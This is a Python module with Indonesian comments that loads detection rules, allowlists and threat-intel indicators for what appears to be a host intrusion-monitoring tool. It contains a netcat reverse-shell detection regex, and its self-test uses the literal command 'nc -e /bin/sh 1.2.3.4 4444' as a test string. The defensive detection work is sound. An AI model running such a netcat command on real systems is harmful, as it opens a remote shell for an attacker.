"""rules.py — aturan deteksi eksternal (JSON/YAML) + allowlist.

Aturan ditulis tanpa mengubah kode. Berkas dimuat relatif ke direktori ini
(dapat di-override lewat NW_RULES_FILE / NW_ALLOWLIST_FILE).

Format rule (array):
  {
    "name": "netcat_reverse_shell",
    "severity": "high",
    "source": "exec",           # exec | journal | network
    "match": "(?i)\\bnc\\b.*-e",
    "threshold": 1,             # jumlah match minimum
    "window": 15,               # menit (opsional, default 15)
    "message": "netcat -e (possible reverse shell)"
  }

Format allowlist (objek):
  {"ips": ["10.0.0.5"], "procs": ["backup"], "rules": ["conn_spike"], "paths": ["^/etc/ssl/"]}
  - ips/procs/rules: exact match; paths: regex pada path.

Format threat-intel lokal (objek) — NW_IOC_FILE / iocs.json:
  {"domains": ["evil.tk"], "ips": ["203.0.113.9"], "regex": ["(?i)\\.top$"]}
"""
import json
import os
import re

_HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_RULES = os.environ.get("NW_RULES_FILE", os.path.join(_HERE, "rules.json"))
DEFAULT_ALLOW = os.environ.get("NW_ALLOWLIST_FILE", os.path.join(_HERE, "allowlist.json"))
DEFAULT_IOC = os.environ.get("NW_IOC_FILE", os.path.join(_HERE, "iocs.json"))


def _read(path):
    try:
        with open(path) as f:
            return f.read()
    except OSError:
        return None


def _load_file(path):
    text = _read(path)
    if text is None:
        return None
    if path.endswith((".yml", ".yaml")):
        try:
            import yaml
            return yaml.safe_load(text)
        except ImportError:
            return None
    try:
        return json.loads(text)
    except ValueError:
        return None


def _mtime(path):
    try:
        return os.path.getmtime(path)
    except OSError:
        return None


_rules_cache = (None, [])
_allow_cache = (None, None)
_ioc_cache = (None, None)


def load_rules(path=None):
    """Daftar rule valid; reload otomatis bila berkas berubah."""
    global _rules_cache
    p = path or DEFAULT_RULES
    mt = _mtime(p)
    if mt is not None and _rules_cache[0] == mt:
        return _rules_cache[1]
    data = _load_file(p)
    out = [r for r in (data or []) if isinstance(r, dict) and r.get("match") and r.get("source")]
    _rules_cache = (mt, out)
    return out


def load_allowlist(path=None):
    """Allowlist ternormalisasi (set untuk ips/procs/rules, regex untuk paths)."""
    global _allow_cache
    p = path or DEFAULT_ALLOW
    mt = _mtime(p)
    if _allow_cache[1] is not None and _allow_cache[0] == mt:
        return _allow_cache[1]
    data = _load_file(p)
    data = data if isinstance(data, dict) else {}
    result = {
        "ips": set(data.get("ips") or []),
        "procs": set(data.get("procs") or []),
        "rules": set(data.get("rules") or []),
        "paths": [re.compile(x) for x in (data.get("paths") or [])],
    }
    _allow_cache = (mt, result)
    return result


def load_iocs(path=None):
    """Threat-intel lokal: {"domains":[...], "ips":[...], "regex":[...]}.

    domains/ips = exact (case-insensitive untuk domain); regex diuji ke host.
    """
    global _ioc_cache
    p = path or DEFAULT_IOC
    mt = _mtime(p)
    if _ioc_cache[1] is not None and _ioc_cache[0] == mt:
        return _ioc_cache[1]
    data = _load_file(p)
    data = data if isinstance(data, dict) else {}
    result = {
        "domains": {str(d).lower() for d in (data.get("domains") or [])},
        "ips": set(data.get("ips") or []),
        "regex": [re.compile(x) for x in (data.get("regex") or [])],
    }
    _ioc_cache = (mt, result)
    return result


def matches(rule, value):
    """True bila `value` cocok dengan pola regex rule (pola rusak -> False)."""
    try:
        return re.search(rule["match"], value or "") is not None
    except re.error:
        return False


if __name__ == "__main__":
    import tempfile
    d = tempfile.mkdtemp()
    rp = os.path.join(d, "r.json")
    with open(rp, "w") as f:
        json.dump([{"name": "x", "source": "exec", "match": r"(?i)\bnc\b.*-e"}], f)
    rs = load_rules(rp)
    assert len(rs) == 1, rs
    assert matches(rs[0], "nc -e /bin/sh 1.2.3.4 4444")
    assert not matches(rs[0], "ls -la")
    ap = os.path.join(d, "a.json")
    with open(ap, "w") as f:
        json.dump({"ips": ["10.0.0.5"], "paths": ["^/etc/ssl/"]}, f)
    al = load_allowlist(ap)
    assert "10.0.0.5" in al["ips"] and al["paths"][0].search("/etc/ssl/x.pem")
    ip_ = os.path.join(d, "i.json")
    with open(ip_, "w") as f:
        json.dump({"domains": ["Evil.TK"], "ips": ["203.0.113.9"], "regex": [r"\.top$"]}, f)
    io = load_iocs(ip_)
    assert "evil.tk" in io["domains"] and "203.0.113.9" in io["ips"]
    assert io["regex"][0].search("x.top")
    print("[ok] rules.py load/match/allowlist/iocs valid")
